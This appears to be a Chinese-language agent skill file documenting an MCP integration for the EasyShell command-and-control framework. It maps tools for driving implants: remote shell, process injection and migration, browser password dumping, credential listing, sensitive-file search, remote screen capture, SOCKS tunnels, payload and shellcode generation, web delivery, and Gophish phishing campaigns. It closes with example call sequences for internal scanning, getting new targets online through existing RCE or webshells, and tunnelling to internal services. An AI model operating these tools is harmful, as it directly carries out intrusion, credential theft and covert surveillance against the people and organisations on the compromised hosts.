---
name: easyshell-mcp
description: >-
  EasyShell MCP 工具全集与 server/web API 映射：诊断、文件、隧道、后渗透、插件、
  载荷生成、邮件钓鱼。用户补充 MCP 功能、查 API 对应关系、或开发 easyshell 时使用。
---

# EasyShell MCP 工具参考（easyshell-mcp）

完整安装见 `easyshell-package/README.md`（支持 Cursor / Claude Code / Codex / DSH）。

## 工具名与平台差异

| 平台 | 工具名形态 |
|------|-----------|
| Cursor / Claude Code / Codex | `easyshell_exec_cmd` |
| DSH（DeepSeek Harness） | `mcp__easyshell__easyshell_exec_cmd` |

DSH 由 `$DSH_HOME/cordis.patch.yml` 里的 `mcp-easyshell` 行挂载
（`easyshell_config.py --target dsh`）；`patchReload: live` 的 profile 热重载，装完即用、无需重启。

## 架构

```
MCP (server.py)
  → easyshell_api.py（AES-GCM + RSA，与 easyshell_web 一致）
  → easyshell_server /prod-api/api
  → 植入体
```

| 组件 | 说明 |
|------|------|
| MCP 服务 | `easyshell-package/easyshell-mcp/server.py` |
| API 客户端 | `easyshell-package/easyshell-mcp/easyshell_api.py` |
| 一键配置 | `easyshell-package/easyshell-mcp/easyshell_config.py` |

## 功能覆盖矩阵（Skills vs 现有能力）

> 对照 Web 顶栏模块与 TeamServer API。

| 功能模块 | Web 入口 | Skills | MCP |
|----------|----------|--------|-----|
| 仪表盘 | /home | ✅ | diagnose / server_info |
| 客户端列表 | /Clients | ✅ easyshell-real | list_clients / get_client |
| 客户端分组 / 拓扑 | /Clients | ✅ easyshell-payload | list/set_client_groups |
| 批量命令 | /Clients 分组菜单 | ✅ easyshell-payload | batch_exec |
| 交互终端 | /client/shell | ✅ easyshell-real | exec_cmd（轮询） |
| 交互 WS 终端 | 同上（WebSocket） | △ easyshell-payload | — |
| 文件管理 | /client/files | ✅ | list/read/upload/delete |
| 文件 mkdir/rename/stage | 文件页 | — | — |
| 下载管理 | /Auxiliary | ✅ | request/list/pull_download |
| 进程 / 注入 / 迁移 | /client/pid | ✅ | list/kill/inject/migrate |
| 屏幕截屏 / 归档历史 | /client/screen | ✅ easyshell-real | capture / history / history_get / history_delete |
| 屏幕键鼠实时 / 录屏 | /client/screen（WS 流） | △ easyshell-payload | —（仅 Web） |
| HVNC | 客户端菜单 | △ easyshell-payload | — |
| 网络代理 SOCKS5 | /Tunnel | ✅ | start/stop/list/test/probe/reconcile/curl |
| 正向转发 forward | /Tunnel | ✅ | start_tcp_tunnel（Type=forward，兼容 tcp/stcp/http） |
| 反向映射 backward | /Tunnel | ✅ | socks5/start（Type=backward，原 rport） |
| 多级 HOP 路由 | /Tunnel、拓扑 | ✅ | GET socks5/route；ParentUid → HOP 链 |
| 拓扑 ParentUid | /Clients 拓扑 | ✅ easyshell-real | set/get_topology_parent |
| 信息扫描 / 浏览器密码 | /client/auxiliary | ✅ | search/dump_browser |
| 脚本菜单 CNA | /client/script-plugins | ✅ | list_script_plugins |
| 监听器 | /Listeners | ✅ | list/add/control |
| Web 投递 | /Listeners → Web 投递 | ✅ easyshell-payload | start/list/webdelivery_control |
| 客户端生成 GenServer | /Server | ✅ easyshell-payload | gen_payload |
| Shellcode stageless | /Server | ✅ easyshell-payload | gen_shellcode |
| Shellcode stage 分阶段 | /Server、监听器 | △ easyshell-payload | — |
| 插件运行 | /Plugins | ✅ | memory_exec / execute_plugin |
| 凭据列表 | 脚本插件面板 | ✅ | list_credentials |
| 邮件钓鱼 Gophish | /Gophish | ✅ easyshell-phishing | gophish_*（14 个：CRUD/结果/导入/附件） |
| 系统设置 / 审计 / 数据库 | /System | △ easyshell-payload | — |
| 本机 HTTP 探测 | — | ✅ lateral | send_http |

**结论：** 实战主链路 + 载荷投递 + 钓鱼 + 分组批量 + **单次截屏/归档历史** **已覆盖**；
实时键鼠 / HVNC / WS 终端、Stage 分阶段 shellcode、系统运维类仍 **仅 Web**。

---

## MCP 工具 → Server API → Web 功能

### 基础 / 诊断

| MCP 工具 | API | Web 页面 |
|----------|-----|----------|
| `easyshell_diagnose` | server-runtime + clientslist + socks5/list | 仪表盘 |
| `easyshell_server_info` | client/server-runtime | /home |
| `easyshell_list_clients` | client/clientslist | /Clients |
| `easyshell_set_sleep` | client/sleep | 客户端右键菜单 |
| `easyshell_clear_shell` | client/shell/clearshellcontent | 交互终端 |

### Shell 命令

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_exec_cmd` | sendcommand + getshellcontent | ClientShell |

### 文件

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_list_drives` | client/file/drives | /client/files |
| `easyshell_list_dir` | client/file/tree | /client/files |
| `easyshell_read_file` | client/file/filecontent | /client/files |
| `easyshell_upload_file` | client/file/upload (multipart) | /client/files |
| `easyshell_delete_file` | client/file/delete | /client/files |

### 进程

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_list_processes` | client/pid | /client/pid |

### 隧道

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_start_socks5` | socks5/start（`GroupKey` 可选，同端口多 implant 轮询） | /Tunnel, /client/socks5 |
| `easyshell_stop_socks5` | socks5/close + delete | 同上 |
| `easyshell_list_tunnels` | socks5/list（含 Phase / GroupKey） | 同上 |
| `easyshell_tunnel_test` | socks5/test（快速：端口+植入体在线） | 同上 |
| `easyshell_tunnel_probe` | socks5/probe（深度：SOCKS5 CONNECT / TCP 链路） | 隧道页「端到端」 |
| `easyshell_tunnel_reconcile` | socks5/reconcile（校正异常监听） | 隧道页「校正异常」 |
| `easyshell_tunnel_curl` | 本机 curl --socks5 | — |

### 插件 / 内存执行

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_memory_exec` | plugin/memory-exec | ClientShell, /Plugins |
| `easyshell_list_plugins` | plugin/memory-exec-candidates | 内存执行下拉 |
| `easyshell_list_script_plugins` | client/script-plugins/manifest | /client/script-plugins |
| `easyshell_list_listeners` | listener/list | /Listeners |

### 后渗透

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_search_sensitive` | client/searchsensitive | /client/auxiliary |
| `easyshell_list_sensitive` | sensitive/list/:uid | 同上 |
| `easyshell_read_sensitive` | sensitive/content/:id | 同上 |
| `easyshell_dump_browser` | client/dumpbrowser | postexHelper |
| `easyshell_list_dump_browser` | dumpbrowser/list/:uid | 同上 |
| `easyshell_list_credentials` | credentials/list | 脚本插件凭据面板 |

### 屏幕截屏（对话展示）

> 单次截屏是同步 REST（`GET client/screen/capture`，同步等植入体回包）；
> 实时键鼠/录屏是 WebSocket 流（ws/screen），MCP 不支持。
> 图片默认落 **MCP 工作目录 easyshell_screenshots/**（env `EASYSHELL_SCREENSHOT_DIR` 可改），
> 工具返回本地路径后，用图像读取/查看能力打开即可在对话中展示并分析。

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_screen_capture` | GET client/screen/capture → 落盘 + POST screen/history（归档） | /client/screen 单次截屏 |
| `easyshell_screen_history` | GET client/screen/history | 截屏历史抽屉 |
| `easyshell_screen_history_get` | GET client/screen/history/file（明文 query 下载） | 历史下载 |
| `easyshell_screen_history_delete` | DELETE client/screen/history | 历史删除 |

### 本机 HTTP（不经植入体）

| MCP 工具 | 说明 |
|----------|------|
| `easyshell_send_http` | MCP 主机直连 HTTP，用于 Nacos/禅道等 |

### 植入体详情 / 进程 / 备注

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_get_client` | client/clientslist | /Clients |
| `easyshell_get_note` / `save_note` | client/note/* | /client/notes |
| `easyshell_kill_process` | client/pid/kill | /client/pid |
| `easyshell_inject_process` | client/pid/inject | /client/pid |
| `easyshell_migrate_process` | client/pid/migrate | /client/pid |

### 文件下载链

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_request_download` | client/file/download | /client/downloads |
| `easyshell_list_downloads` | client/downloads/info | 同上 |
| `easyshell_pull_download` | client/downloads/downloaded_file | 同上 |
| `easyshell_upload_status` | client/uploads/info | /client/files |

### 载荷生成 / Web 投递 / 钓鱼 Hub

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_gen_payload` | client/GenServer | /Server |
| `easyshell_gen_shellcode` | shellcode/stageless | /Server |
| `easyshell_start_webdelivery` | webdelivery/start | /Listeners → Web 投递 |
| `easyshell_webdelivery_control` | webdelivery/close\|delete\|open\|temp-* | 同上 |
| `easyshell_gophish_status` | gophish-hub/status | /Gophish |
| `easyshell_gophish_build_attachment` | gophish-hub/build-attachment | 模板 → 载荷附件 |
| `easyshell_gophish_{list,create,update,delete,batch_delete}` | gophish/api/{resource}(/batch_delete) | /Gophish 各 Tab |
| `easyshell_gophish_dashboard` | gophish/api/campaigns/summary | /Gophish 首页 |
| `easyshell_gophish_campaign_results` | gophish/api/campaigns/{id}/results | 活动结果页 |
| `easyshell_gophish_campaign_control` | …/complete、…/results/retry_failed | 结果页操作 |
| `easyshell_gophish_send_test_email` | gophish/api/util/send_test_email | SMTP → 测试 |
| `easyshell_gophish_import_{group,site,email}` | gophish/api/import/* | 组/落地页/模板导入 |

### 客户端分组 / 批量

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_list_client_groups` | client/groups | /Clients 拓扑 |
| `easyshell_set_client_group` | client/group | 同上 |
| `easyshell_batch_exec` | sendcommand × N | 分组 → 批量命令 |

### 监听器 / 正向连接 / Web 投递

| MCP 工具 | API | Web |
|----------|-----|-----|
| `easyshell_add_listener` | listener/add | /Listeners |
| `easyshell_listener_control` | listener/open\|close\|delete | 同上 |
| `easyshell_forward_connect` | forward-connection | /Tunnel |
| `easyshell_list_webdelivery` | webdelivery/list | /Listeners |
| `easyshell_start_tcp_tunnel` | socks5/start (Type=forward，兼容 tcp) | /Tunnel |
| `easyshell_start_stcp_tunnel` | socks5/start (Type=forward + Sk) | /Tunnel |
| `easyshell_start_http_tunnel` | socks5/start (Type=forward/http) | /Tunnel |
| `easyshell_get_tunnel_route` | GET socks5/route | 多级路由查询 |
| `easyshell_set_topology_parent` | POST client/topology/parent | 拓扑 ParentUid |
| `easyshell_start_backward_tunnel` | socks5/start (Type=backward) | 反向映射 |
| `easyshell_execute_plugin` | plugin/execute | /Plugins |

### 仅 Web / API（暂无 MCP 工具）

| 能力 | API | Web |
|------|-----|-----|
| 客户端退出 | client/exit、client/exit/batch | 客户端右键 |
| 屏幕键鼠实时 / 录屏流 | client/screen/input、keylog、ws/screen | /client/screen |
| HVNC | client/hvnc/*、ws/hvnc | 客户端菜单 |
| 交互 WS Shell | ws/interactive | /client/shell |
| Shellcode stage 分阶段 | shellcode/stage、stage2-url | /Server、监听器 |
| 文件 mkdir/rename | client/file/mkdir、rename | /client/files |
| Linux 执行 | bin/executelinuxscript、executelinuxbin | /Plugins |
| 凭据 dump / pypykatz | credentials/dumps | 后渗透面板 |
| Gophish 活动/模板/SMTP CRUD | /gophish/api/* | /Gophish（MCP：`gophish_*` 14 个工具已覆盖） |
| 系统设置 / 审计 / 数据库 / 用户 | settings/*、audit/*、database/* | /System |

### 邮件钓鱼（Gophish Hub — Web 详细操作）

| 能力 | API | MCP 工具 |
|------|-----|----------|
| 活动 / 模板 / SMTP / 落地页 CRUD | `/gophish/api/*` | `easyshell_gophish_list/create/update/delete/batch_delete` |
| 活动结果 / 凭据 | `campaigns/{id}/results`、`/summary` | `easyshell_gophish_campaign_results`、`dashboard` |
| 归档 / 重投失败 | `campaigns/{id}/complete`、`results/retry_failed` | `easyshell_gophish_campaign_control` |
| 导入用户组 / EML / 克隆站点 | `import/*` | `easyshell_gophish_import_group/email/site` |
| 测试邮件 | `util/send_test_email` | `easyshell_gophish_send_test_email` |

> `gophish/` 前缀跳过 AES 封装（`api_crypto.go` 的 `shouldSkipAPICrypto`），MCP 侧走
> `skip_encrypt=True`，明文 JSON + JWT 即可；路径白名单见 `proxy_security.go`。
> campaign 用 **name** 引用 template/page/smtp/groups。完整 SOP 见 [[easyshell-phishing]]。

**完整使用教程：** [easyshell-package/README.md](../../easyshell-package/README.md)

## MCP 常见坑（Agent 必读）

| 问题 | 原因 | 正确做法 |
|------|------|----------|
| 上传/命令「已下发」但目标无文件 | 旧版 `list_clients` 只展示 UID 前 12 位，误用截断 UID 会导致 `SendCommandBytes: 无可用传输层` | 使用 **完整 32 位 UID**；或调用 `easyshell_get_client`；新版 MCP 支持 UID 前缀自动解析 |
| `upload_status` 全显示 `?` | JSON 字段为 `fileName`/`uploadPart`/`status`，非 PascalCase | 已修复；应看到 `done` / `dispatching` / `error` |
| `upload_file` 立即返回成功 | API 只表示「入队」，植入体接收需轮询 | 新版 MCP 会等到 `status=done` 或报错再返回 |
| `remote_path` 写目录 | 参数名为路径但需 **含文件名** | `C:/Users/Muhan/Desktop/6f7a.jpg`，不是只写 `Desktop/` |
| `list_dir` 误报空目录 | API 返回 `entries` 数组，旧 MCP 只读 `items`/`children` | 已修复；应能列出 Desktop 下文件 |
| `screen_capture` 超时/无回包 | 慢 Beacon（http/dns sleep 大）或植入体离线 | 先 `easyshell_set_sleep(uid, 3)`，`timeout` 拉大到 300；离线会明确报错 |
| `screen_capture` 返回非图像 | Windows 宿主无桌面会话 / GDI 截屏失败 | 看 Shell 中 `!Error`；服务端只收有效 Base64 图像 |

**文件上传标准流程：**

```python
easyshell_list_clients()          # 取完整 UID
easyshell_upload_file(
    uid="8467e2e328fda321edd5a5525dda6bcf",
    local_path=r"C:\Users\doki\Desktop\file.jpg",
    remote_path="C:/Users/Muhan/Desktop/file.jpg",
)
easyshell_list_dir(uid, "C:/Users/Muhan/Desktop")  # 验证
```

## 快速场景

```python
# 1. 诊断
easyshell_diagnose()

# 2. 内网信息收集
easyshell_list_processes(uid)
easyshell_search_sensitive(uid, "C:/")
easyshell_list_sensitive(uid)  # 等 30s 后

# 3. fscan 内存执行
easyshell_memory_exec(uid, "easyshell_plugins/tools/fscan.exe", "inline-bin", "-h 10.0.0.0/24 -np -o C:/r.txt")
easyshell_read_file(uid, "C:/r.txt")

# 4. 新目标上线（优先「一键上线」，不要先想着 web 分发）
easyshell_list_listeners()                     # 确认有 open 监听器，记 protocol://connectAddress
# → TeamServer 控制台对该监听器开「一键上线」，把那条命令直接在目标上执行（走已有 RCE/webshell）
# → 窗口期：能开「监听器一键上线（永久）」就开；不能就临时开启并保持运行，没上线就重新开窗
easyshell_list_clients(online_only=True)       # 轮询确认上线
# 仅当目标没有命令执行能力、必须自己下载时才用下面这条：
easyshell_start_webdelivery("websocket://c2:443", "windows", "amd64", "8088")

# 5. 隧道 + Nacos
easyshell_start_socks5(uid, port=1080)
# 多植入体负载组（同端口轮询，参考 frp group）
easyshell_start_socks5(uid_a, port=1080, group_key="scan")
easyshell_start_socks5(uid_b, port=1080, group_key="scan")
easyshell_tunnel_test(uid, 1080)          # 快速探测
easyshell_tunnel_probe(uid, 1080, target="8.8.8.8:53")  # SOCKS5 端到端
easyshell_tunnel_curl(1080, "http://192.168.1.10:8848/nacos/")
easyshell_send_http("http://直连目标:8848/nacos/v1/auth/users?pageNo=1&pageSize=10", headers="User-Agent: Nacos-Server")

# 6. 远程截屏 → 对话展示
easyshell_screen_capture(uid)                # 截屏：本机 easyshell_screenshots/xxx.png + 归档 id
easyshell_screen_history(uid)                # 列出该 uid 截屏归档
easyshell_screen_history_get(42)             # 回看/下载归档 id=42 到本机展示
# 展示：用图像查看能力打开返回的本地图片路径即可在对话中看到截图
```

## 关联 Skills

- [easyshell-payload](../easyshell-payload/SKILL.md) — 载荷生成与 Web 投递
- [easyshell-phishing](../easyshell-phishing/SKILL.md) — 邮件钓鱼演练 SOP
- [easyshell-real](../easyshell-real/SKILL.md) — C2 实战 SOP
- [easyshell-lateral](../easyshell-lateral/SKILL.md) — 内网横向
- [easyshell-pentest](../easyshell-pentest/SKILL.md) — 架构与漏洞链
